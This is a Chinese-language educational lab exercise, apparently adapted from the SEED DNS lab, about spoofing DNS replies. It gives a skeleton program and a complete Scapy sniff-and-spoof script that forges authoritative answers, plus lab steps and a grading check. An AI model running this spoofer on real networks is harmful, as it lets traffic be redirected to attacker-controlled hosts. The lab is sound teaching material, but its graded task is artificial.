用户在网页浏览器里输入网站的名字（一个主机名，比如 `www.example.com`）时，用户的电脑会向本地 DNS 服务器询问这个主机名的 IP 地址。攻击者可以嗅探这个 DNS 请求，立即生成一个假的 DNS 应答，发回给用户机器。如果假应答比真应答先到，用户机器就会接受它。

在 `seed@VM` 标签页里编写一个发动这种攻击的程序。下面是代码框架。本任务末尾的“指南”里有一个包含几种记录的 DNS 数据包示例，SEED 教材里也有详细的指导。

```python
#!/usr/bin/env python3
from scapy.all import *
import sys

NS_NAME = "example.com"

def spoof_dns(pkt):
  if (DNS in pkt and NS_NAME in pkt[DNS].qd.qname.decode('utf-8')):
    print(pkt.sprintf("{DNS: %IP.src% --> %IP.dst%: %DNS.id%}"))

    ip = IP(...)           # Create an IP object
    udp = UDP(...)         # Create a UPD object
    Anssec = DNSRR(...)    # Create an answer record
    dns = DNS(...)         # Create a DNS object
    spoofpkt = ip/udp/dns  # Assemble the spoofed DNS packet
    send(spoofpkt)

myFilter = "..."    # Set the filter
pkt=sniff(iface='seednet', filter=myFilter, prn=spoof_dns)
```

在用户机器上，由 `dig` 扮演用户。它让用户机器向本地 DNS 服务器发送一个 DNS 查询。如果服务器的缓存里没有答案，服务器就会自己向 `example.com` 域名的权威域名服务器发出查询。

1. 在 `user` 标签页里运行 `dig www.example.com`，看看攻击之前的回答。
2. 在 `local-server` 标签页里，用 `rndc flush` 清空本地 DNS 服务器的缓存。如果缓存里有答案，本地 DNS 服务器的应答会比你伪造的应答更快，你的攻击就不可能成功。
3. 在 `seed@VM` 标签页里用 `sudo python3` 启动你的程序，让它一直运行。
4. 在 `user` 标签页里再运行一次 `dig www.example.com`。如果你的攻击奏效，应答里显示的就是你伪造的信息。

> **Questions:** 攻击后的应答和攻击前的有什么不同？为了让用户机器接受，你的应答必须照抄用户查询中的哪些字段？和[伪造应答](#concepts-forging-a-reply)对照一下。

> **Differs from SEED:** SEED 的 `iface` 是 `br-43d947d991eb`；这里是 `seednet`。SEED 提到一个“潜在问题”：在容器里嗅探和伪造可能很慢，伪造的数据包会比真实的晚到。于是 SEED 用 `tc qdisc add dev eth0 root netem delay 100ms` 让路由器的出站流量变慢。这个内核没有 `tc netem`，所以没有这条命令。作为替代，`example.com` 的替身服务器（`10.8.0.23`）会把每个回答推迟 400 ms 再发出，让你的程序（在这台模拟的机器上大约需要 150 ms）能赢得这场竞赛。其他替身服务器（根服务器和 `com`）会立即应答。

### 指南

本实验的好几个任务都要用到 Scapy。下面的示例代码嗅探一个 DNS 查询，然后伪造一个 DNS 应答：回答部分有一条记录，权威部分有两条，附加部分有两条。代码是 `dns_sniff_spoof.py`，在你的实验文件的 `volumes` 文件夹（`~/lab/volumes`）里。

```python
#!/usr/bin/env python3
from scapy.all import *

def spoof_dns(pkt):
  if (DNS in pkt and 'www.example.net' in pkt[DNS].qd.qname.decode('utf-8')):

    # Swap the source and destination IP address
    IPpkt = IP(dst=pkt[IP].src, src=pkt[IP].dst)

    # Swap the source and destination port number
    UDPpkt = UDP(dport=pkt[UDP].sport, sport=53)

    # The Answer Section
    Anssec = DNSRR(rrname=pkt[DNS].qd.qname, type='A',
                 ttl=259200, rdata='10.0.2.5')

    # The Authority Section
    NSsec1 = DNSRR(rrname='example.net', type='NS',
                   ttl=259200, rdata='ns1.example.net')
    NSsec2 = DNSRR(rrname='example.net', type='NS',
                   ttl=259200, rdata='ns2.example.net')

    # The Additional Section
    Addsec1 = DNSRR(rrname='ns1.example.net', type='A',
                    ttl=259200, rdata='1.2.3.4')
    Addsec2 = DNSRR(rrname='ns2.example.net', type='A',
                    ttl=259200, rdata='5.6.7.8')

    # Construct the DNS packet
    DNSpkt = DNS(id=pkt[DNS].id, qd=pkt[DNS].qd, aa=1, rd=0, qr=1,  # (1)
                 qdcount=1, ancount=1, nscount=2, arcount=2,
                 an=Anssec, ns=NSsec1/NSsec2, ar=Addsec1/Addsec2)

    # Construct the entire IP packet and send it out
    spoofpkt = IPpkt/UDPpkt/DNSpkt
    send(spoofpkt)

# Sniff UDP query packets and invoke spoof_dns().
f = 'udp and dst port 53'
pkt = sniff(iface='seednet', filter=f, prn=spoof_dns)               # (2)
```

（2）处的接口名是 `seednet`。（1）处构造 DNS 载荷：DNS 头部和数据。它的字段如下：

- `id`：事务 ID，与请求中的相同。
- `qd`：查询域名（Query Domain），与请求中的相同。
- `aa`：权威应答（Authoritative answer，1 表示回答中包含权威应答）。
- `rd`：期望递归（Recursion Desired，0 表示禁用递归查询）。
- `qr`：查询/应答位（Query Response，1 表示应答）。
- `qdcount`：查询域名的数量。
- `ancount`：回答部分的记录数。
- `nscount`：权威部分的记录数。
- `arcount`：附加部分的记录数。
- `an`：回答部分。
- `ns`：权威部分。
- `ar`：附加部分。

> **Check:** 检查在你的程序运行时，从 `user` 向本地 DNS 服务器 `10.9.0.53` 发送一个 `www.example.com` 的查询。如果回答的地址不是真实地址，检查就通过。所以按下检查时，让你的程序保持运行。如果本地服务器的缓存里已经有答案，它会直接用缓存应答。所以检查还会查询 `example.com` 下的另一个名字：真实服务器上没有这个名字，缓存里也没有。为了让检查看到攻击，`local-server` 和 `user` 必须保持实验设置的样子。
